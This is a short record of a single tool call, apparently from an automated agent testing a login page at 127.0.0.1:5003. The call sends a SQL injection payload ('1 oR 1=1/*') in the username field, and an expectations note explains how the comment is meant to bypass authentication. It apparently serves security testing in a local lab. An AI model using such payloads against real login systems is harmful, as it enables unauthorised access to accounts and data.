# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, if username is unquoted in SQL AND /* is not filtered, comment kills rest of WHERE clause making OR 1=1 always true","directly_call_identifier":"login_unquoted_username_or_comment","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"content-type":"application/x-www-form-urlencoded","https":"auto","method":"POST","post-params":"username=1 oR 1=1/*\u0026password=x\u0026role=employee","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:5003/login"}}
```

